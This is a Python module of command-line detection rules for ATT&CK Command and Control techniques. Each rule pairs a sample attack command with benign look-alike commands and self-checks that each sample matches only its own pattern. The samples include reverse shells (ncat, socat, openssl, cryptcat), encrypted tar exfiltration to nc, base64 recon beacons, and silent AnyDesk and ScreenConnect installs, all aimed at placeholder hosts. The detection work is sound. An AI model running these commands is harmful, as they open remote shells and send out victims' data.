                '^(?:\\S*[\\\\/])?plink(?:\\.exe)?\\b(?=.*\\s-(?-i:R)\\s*(?:\\d|[\\w.\\[\\]:*-]*:\\d))',
                ''),
               ('chisel_client_reverse_socks',
                'chisel client 203.0.113.30:8443 R:socks',
                '^(?:\\S*[\\\\/])?chisel(?:\\.exe)?\\b(?=.*\\sclient\\b)(?=.*\\s(?-i:R):(?:socks|[\\w.]*:?\\d+:))',
                '')],
 'T1090.004': [('curl_host_header_front',
                'curl -s -H "Host: c2.example.net" https://cdn-front.example/assets/app.js',
                '^(?:\\S*[\\\\/])?curl(?:\\.exe)?\\b(?=.*\\s(?:-H|--header)\\s*["\']?Host:\\s*([\\w.-]+))(?=.*\\shttps://(?!\\1\\b)[a-z][\\w-]*(?:\\.[\\w-]+)+)',
                ''),
               ('wget_host_header_front',
                'wget -q -O- --header="Host: c2.example.net" https://cdn-front.example/news',
                '^(?:\\S*[\\\\/])?wget(?:\\.exe)?\\b(?=.*\\s--header[= '
                ']\\s*["\']?Host:\\s*([\\w.-]+))(?=.*\\shttps://(?!\\1\\b)[a-z][\\w-]*(?:\\.[\\w-]+)+)',
                '')],
 'T1132.001': [('bash_base64_subst_to_http',
                'bash -c "curl -s -d $(id | base64 -w0) http://203.0.113.80/b"',
                '^(?:\\S*[\\\\/])?(?:ba|z|da)?sh\\b(?=.*\\$\\(\\s*(?:id|whoami|hostname|uname(?:\\s+-\\w+)?|cat\\s+/etc/\\S+|ifconfig|ip\\s+a(?:ddr)?|ps\\s+\\w+|ls\\s+[^)|]*)\\s*\\|\\s*base64\\b)(?=.*\\b(?:curl|wget|nslookup|dig)\\b)',
                'SYNTHETIC'),
               ('powershell_tobase64_web_send',
                'powershell.exe -nop -c '
                '"$d=[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((whoami)));iwr '
                'http://203.0.113.80/b?d=$d"',
                '^(?:\\S*[\\\\/])?(?:powershell|pwsh)(?:\\.exe)?\\b(?=.*ToBase64String\\(\\s*\\[[\\w.]*Encoding\\]::\\w+\\.GetBytes\\(\\s*\\(?\\s*(?:whoami|hostname|systeminfo|ipconfig|\\$env:|Get-(?:Process|ChildItem|LocalUser|NetIPAddress)|net\\s+user))(?=.*\\b(?:iwr|Invoke-WebRequest|irm|Invoke-RestMethod|Net\\.WebClient)\\b)',
                'SYNTHETIC')],
 'T1205.001': [('knock_client_sequence',
                'knock -v 203.0.113.110 7000 8000 9000',
                '^(?:\\S*[\\\\/])?knock(?:\\.exe)?\\b(?=.*(?:\\s\\d{1,5}(?::(?:tcp|udp))?){2,}(?:\\s|$))',
                ''),
               ('nmap_knock_loop',
                'bash -c "for p in 7000 8000 9000; do nmap -Pn --host-timeout 201 --max-retries 0 '
                '-p $p 203.0.113.110; done"',
                '^(?:\\S*[\\\\/])?(?:ba|z|da)?sh\\b(?=.*\\bfor\\s+\\w+\\s+in(?:\\s+\\d{1,5}){2,}\\s*;)(?=.*\\bnmap\\b)(?=.*\\s--max-retries[= '
                ']0\\b)',
                '')],
 'T1219.001': [('vscode_cli_tunnel_accept_terms',
                'code tunnel --accept-server-license-terms --name dev-9f2',
                '^(?:\\S*[\\\\/])?code(?:-tunnel|-insiders)?(?:\\.exe|\\.cmd)?\\b(?=.*\\stunnel\\b)(?=.*\\s--accept-server-license-terms\\b)',
                ''),
               ('devtunnel_host_anonymous',
                'devtunnel host -p 3389 --allow-anonymous',
                '^(?:\\S*[\\\\/])?devtunnel(?:\\.exe)?\\b(?=.*\\shost\\b)(?=.*\\s(?:--allow-anonymous|-a)\\b)',
                '')],
 'T1219.002': [('anydesk_set_password_piped',
                'cmd.exe /c echo Pa55w0rd! | C:\\ProgramData\\AnyDesk.exe --set-password',
                '^(?:\\S*[\\\\/])?(?:cmd|powershell|pwsh)(?:\\.exe)?\\b(?=.*\\|\\s*\\S*anydesk(?:\\.exe)?\\b.*\\s--set-password\\b)',
                ''),
               ('anydesk_silent_install_userwritable',
                'C:\\Users\\Public\\AnyDesk.exe --install C:\\ProgramData\\AnyDesk '
                '--start-with-win --silent',
                '^(?:\\S*[\\\\/])?anydesk(?:\\.exe)?\\b(?=.*\\s--install\\s+["\']?(?:C:\\\\ProgramData|C:\\\\Users|C:\\\\Windows\\\\Temp|%ProgramData%|%TEMP%|%APPDATA%|%PUBLIC%))(?=.*\\s--silent\\b)',
                ''),
               ('msiexec_screenconnect_from_ip',
                'msiexec.exe /i http://203.0.113.100/ScreenConnect.ClientSetup.msi /qn',
                '^(?:\\S*[\\\\/])?msiexec(?:\\.exe)?\\b(?=.*\\s[/-](?:i|package)\\s+https?://\\d{1,3}(?:\\.\\d{1,3}){3}[:/]\\S*ScreenConnect\\S*\\.msi)(?=.*\\s[/-]q)',
                '')],
 'T1573.001': [('cryptcat_shell',
                'cryptcat -k S3cr3t 203.0.113.90 4444 -e /bin/sh',
                '^(?:\\S*[\\\\/])?cryptcat(?:\\.exe)?\\b(?=.*\\s-[a-z]*[el][a-z]*\\b)',
                ''),
               ('openssl_enc_pipe_netcat',
                'bash -c "tar cz /home | openssl enc -aes-256-cbc -pbkdf2 -pass pass:x | nc '
                '203.0.113.90 443"',
                '^(?:\\S*[\\\\/])?(?:ba|z|da)?sh\\b(?=.*\\bopenssl\\s+enc\\b[^|]*\\|\\s*(?:nc|ncat|netcat|socat|curl)\\b)',
                'SYNTHETIC')],
 'T1573.002': [('mkfifo_openssl_s_client_revshell',
                'sh -c "mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect '
                '203.0.113.95:443 > /tmp/s; rm /tmp/s"',
                '^(?:\\S*[\\\\/])?(?:ba|z|da)?sh\\b(?=.*\\bopenssl\\s+s_client\\b)(?=.*(?:\\bmkfifo\\b|\\bmknod\\b|\\bsh\\s+-i\\b))',
                ''),
               ('ncat_ssl_exec_shell',
                'ncat --ssl -e /bin/bash 203.0.113.95 443',
                '^(?:\\S*[\\\\/])?ncat(?:\\.exe)?\\b(?=.*\\s--ssl\\b)(?=.*\\s(?:-e|--exec|-c|--sh-exec)\\s)',
                ''),
               ('socat_openssl_exec_shell',
                'socat OPENSSL:203.0.113.95:443,verify=0 EXEC:/bin/bash,pty,stderr',
                '^(?:\\S*[\\\\/])?socat\\b(?=.*\\sOPENSSL:)(?=.*\\s(?:EXEC|SYSTEM):)',
                '')]}

C2_TWINS = {'T1001.002': [('steghide_info',
                'steghide info suspect.jpg',
                'analyst checking an image for embedded data'),
               ('exiftool_read', 'exiftool photo.jpg', 'metadata read')],
 'T1071.001': [('bash_health_poll_loop',
                'bash -c "while true; do curl -s http://10.0.0.8/health; sleep 30; done"',
                'health poller, response not executed'),
               ('powershell_iwr_download',
                'powershell.exe -c "Invoke-WebRequest -Uri https://downloads.example/tool.zip '
                '-OutFile tool.zip"',
                'one-off download to file')],
 'T1071.002': [('ftp_interactive_mirror',
                'ftp.exe mirror.corp.example',
                'interactive ftp to an internal mirror, no script'),
               ('tftp_put_switch_config',
                'tftp -i 10.0.0.2 PUT running-config',
                'network admin backing up switch config')],
 'T1071.003': [('swaks_smtp_test',
                'swaks --to postmaster@corp.example --server 10.0.0.25',
                'SMTP relay test without attachment'),
               ('sendemail_alert',
                'sendemail -f monitor@corp.example -t ops@corp.example -u alert -m "disk full" -s '
                '10.0.0.25',
                'monitoring alert without attachment')],
 'T1071.005': [('mosquitto_sub_sensor',
                'mosquitto_sub -h 10.0.0.9 -t sensors/temp -v',
                'IoT telemetry subscription'),
               ('mosquitto_pub_sensor',
                'bash -c "sensors | mosquitto_pub -h 10.0.0.9 -t lab/temps -s"',
                'publishing sensor readings')],
 'T1090.001': [('netsh_portproxy_show_all',
                'netsh.exe interface portproxy show all',
                'admin inspecting existing port proxies'),
               ('netsh_portproxy_delete',
                'netsh interface portproxy delete v4tov4 listenport=4444 listenaddress=0.0.0.0',
                'cleanup of a port proxy'),
               ('socat_client_connect',
                'socat - TCP:10.0.0.5:80',
                'interactive socat client, no listener relay')],
 'T1090.002': [('ssh_local_forward_bastion',
                'ssh -L 5432:localhost:5432 admin@bastion.corp.example',
                'DBA local forward through internal bastion'),
               ('plink_local_forward',
                'plink.exe -ssh -batch -L 5432:localhost:5432 admin@bastion.corp.example',
                'local forward via plink, no -R'),
               ('plink_raw_mode',
                'plink.exe -raw -P 23 10.0.0.7',
                'raw-mode plink (-raw must not look like -R)'),
               ('chisel_server_internal',
                'chisel server -p 8080',
                'chisel server without client R: remote')],
 'T1090.004': [('curl_accept_header',
                'curl -s -H "Accept: application/json" https://api.example/v1/status',
                'ordinary API call with a non-Host header'),
               ('curl_vhost_test_ip',
                'curl -H "Host: intranet.example" http://10.0.0.5/health',
                'admin vhost test against an internal IP'),
               ('curl_host_header_same_domain',
                'curl -H "Host: www.example" https://www.example/',
                'Host header equal to URL host'),
               ('wget_plain_https',
                'wget -q https://downloads.example/pkg.tar.gz',
                'plain download')],
 'T1132.001': [('certutil_encode_cert',
                'certutil.exe -encode cert.der cert.pem',
                'admin converting a certificate to base64 PEM'),
               ('certutil_hashfile',
                'certutil.exe -hashfile setup.exe SHA256',
                'admin hashing a file'),
               ('bash_base64_decode_backup',
                'bash -c "base64 -d backup.b64 > backup.tar"',
                'local decode, no network'),
               ('powershell_tobase64_file',
                'powershell.exe -c '
                '"[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'logo.png\')) | Set-Content '
                'logo.b64"',
                'local encode, no network'),
               ('bash_curl_basic_auth',
                'bash -c "curl -s -H \\"Authorization: Basic $(echo -n svc:token | base64)\\" '
                'https://api.corp.example/v1/status"',
                'API call with a Basic-auth header (base64 of credentials, not recon)'),
               ('powershell_basic_auth',
                'powershell.exe -c '
                '"$b=[Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes(\'svc:token\')); '
                'iwr https://api.corp.example/v1 -Headers @{Authorization=\\"Basic $b\\"}"',
                'PowerShell API call with a Basic-auth header')],
 'T1205.001': [('knockd_server', 'knockd -d -i eth0', 'server-side knock daemon'),
               ('bash_nc_port_check_loop',
                'bash -c "for p in 22 80 443; do nc -zv 10.0.0.5 $p; done"',
                'admin port reachability check')],
 'T1219.001': [('vscode_open_folder', 'code /home/dev/project', 'developer opening a folder'),
               ('vscode_tunnel_status', 'code tunnel status', 'checking tunnel status'),
               ('devtunnel_host_authenticated',
                'devtunnel host -p 3000',
                'authenticated dev tunnel')],
 'T1219.002': [('anydesk_admin_install',
                'AnyDesk.exe --install "C:\\Program Files (x86)\\AnyDesk" --start-with-win '
                '--create-shortcuts --create-desktop-icon',
                'interactive admin install to Program Files'),
               ('anydesk_get_id', 'AnyDesk.exe --get-id', 'helpdesk reading the client id'),
               ('msiexec_screenconnect_share',
                'msiexec.exe /i \\\\fileserver\\deploy\\ScreenConnect.ClientSetup.msi /qn',
                'software deployment from internal share')],
 'T1573.001': [('openssl_enc_local_backup',
                'openssl enc -aes-256-cbc -salt -pbkdf2 -in backup.tar -out backup.tar.enc',
                'local file encryption'),
               ('bash_tar_openssl_to_file',
                'bash -c "tar cz /data | openssl enc -aes-256-cbc -pbkdf2 -pass '
                'file:/etc/backup.key > /mnt/backup/data.enc"',
                'encrypted backup written to disk')],
 'T1573.002': [('openssl_s_client_tls_check',
                'openssl s_client -connect www.example:443 -servername www.example',
                'TLS handshake check'),
               ('bash_cert_expiry_check',
                'bash -c "echo | openssl s_client -connect www.example:443 2>/dev/null | openssl '
                'x509 -noout -dates"',
                'certificate expiry check pipeline'),
               ('ncat_ssl_client', 'ncat --ssl www.example 443', 'TLS client without exec')]}

C2_SKIPPED = {'T1001.001': 'junk data is padding inside implant protocol; not visible in a process command line',
 'T1001.003': 'protocol/service impersonation is implemented in implant code; no command-line form',
 'T1102.001': 'dead-drop retrieval is an ordinary HTTPS GET to a public service; low-FP pattern '
              'needs service names/content',
 'T1102.003': 'one-way web-service C2 looks like ordinary HTTPS API use; low-FP pattern needs real '
              'service names',
 'T1132.002': 'custom non-standard encoding lives inside implant traffic; no specific command-line '
              'form',
 'T1205.002': 'socket filters are attached by implant code via setsockopt/BPF; no distinctive '
              'command line',
 'T1219.003': 'remote access hardware (IP-KVM) operates outside the host OS process tree',
 'T1568.001': 'fast flux is DNS infrastructure behaviour; observable only in DNS telemetry',
 'T1568.003': 'DNS calculation is done inside malware from resolved IPs; no command-line form'}

SKIPPED = {**DISCOVERY_SKIPPED, **LATERAL_SKIPPED, **COLLECTION_SKIPPED, **IMPACT_SKIPPED, **C2_SKIPPED}


TACTIC_TABLES = {
    "Discovery": (DISCOVERY_VARIANTS, DISCOVERY_TWINS),
    "Lateral Movement": (LATERAL_VARIANTS, LATERAL_TWINS),
    "Collection": (COLLECTION_VARIANTS, COLLECTION_TWINS),
    "Impact": (IMPACT_VARIANTS, IMPACT_TWINS),
    # v14 P-DEPTH5 (PREREG-v14-ADDENDUM-8): Command and Control
    "Command and Control": (C2_VARIANTS, C2_TWINS),
}
DETECTOR_OF_TACTIC = {
    "Discovery": "rule_discovery_cmd",
    "Lateral Movement": "rule_lateral_cmd",
    "Collection": "rule_collection_cmd",
    "Impact": "rule_impact_cmd",
    "Command and Control": "rule_c2_cmd",
}
# Frozen depth-world seed index per tactic (P-DEPTH5): explicit, so adding
# a tactic can never move an existing tactic's world.
WORLD_SEED_INDEX = {"Collection": 0, "Discovery": 1, "Impact": 2,
                    "Lateral Movement": 3, "Command and Control": 4}
TACTIC_OF_DETECTOR = {d: t for t, d in DETECTOR_OF_TACTIC.items()}
TACTIC_OF_DEPTH4 = {sub: t for t, (v, _tw) in TACTIC_TABLES.items() for sub in v}
DEPTH4_SUBS = tuple(sorted(TACTIC_OF_DEPTH4))
_FLAGS = re.IGNORECASE


def _compile(table: dict) -> list:
    """[(sub, variant_id, compiled regex)] in frozen (sub, variant) order."""
    out = []
    for sub in sorted(table):
        for vid, _cmd, rx, _tag in sorted(table[sub], key=lambda v: v[0]):
            out.append((sub, vid, re.compile(rx, _FLAGS)))
    return out


RULES = {t: _compile(v) for t, (v, _tw) in TACTIC_TABLES.items()}


def match_subs(tactic: str, cmdline: str, decode: bool = True) -> list[str]:
    """Sorted distinct sub-techniques of `tactic` whose patterns match any
    view of the command line (raw, normalised argv0 and carets, decoded
    -EncodedCommand; v14 P-CMDNORM, umbra_core.cmdline)."""
    from .cmdline import cmdline_views
    views = cmdline_views(cmdline, decode)
    if not views:
        return []
    return sorted({sub for sub, _vid, rx in RULES[tactic]
                   if any(rx.search(v) for v in views)})


def depth4_subs(rec, tactic: str) -> list[str]:
    """Subs of `tactic` evidenced by the record's command line."""
    return match_subs(tactic, rec.cmdline)


def variant_rows() -> list[tuple]:
    """(tactic, sub, variant_id, cmdline, tag) for every variant, frozen order."""
    return [(t, sub, vid, cmd, tag)
            for t in sorted(TACTIC_TABLES)
            for sub in sorted(TACTIC_TABLES[t][0])
            for vid, cmd, _rx, tag in sorted(TACTIC_TABLES[t][0][sub], key=lambda v: v[0])]


def twin_rows() -> list[tuple]:
    """(tactic, sub, twin_id, cmdline) for every twin, frozen order."""
    return [(t, sub, tid, cmd)
            for t in sorted(TACTIC_TABLES)
            for sub in sorted(TACTIC_TABLES[t][1])
            for tid, cmd, _note in sorted(TACTIC_TABLES[t][1][sub], key=lambda v: v[0])]


def _self_check() -> None:
    """Import-time contract: every variant matches its own sub, no twin
    matches anything, every claimed sub has a twin, no ID is revoked or
    deprecated in ATT&CK v19.2, and each sub sits in exactly one tactic."""
    from .attack_ids import DEPRECATED, REVOKED
    problems = []
    for t, (variants, twins) in TACTIC_TABLES.items():
        for sub, vs in variants.items():
            if sub in REVOKED or sub in DEPRECATED:
                problems.append(f"{sub} revoked/deprecated in v19.2")
            if not twins.get(sub):
                problems.append(f"{sub} has no twin")
            for vid, cmd, _rx, _tag in vs:
                if sub not in match_subs(t, cmd):
                    problems.append(f"{sub}/{vid} does not match its own pattern")
        for sub, ts in twins.items():
            for tid, cmd, _note in ts:
                for t2 in TACTIC_TABLES:
                    hit = match_subs(t2, cmd)
                    if hit:
                        problems.append(f"twin {sub}/{tid} fires {t2} {hit}")
    seen: dict = {}
    for t, (variants, _tw) in TACTIC_TABLES.items():
        for sub in variants:
            if sub in seen:
                problems.append(f"{sub} in two tactics ({seen[sub]}, {t})")
            seen[sub] = t
    if problems:
        raise ValueError("depth4 content contract broken: " + "; ".join(problems))


_self_check()
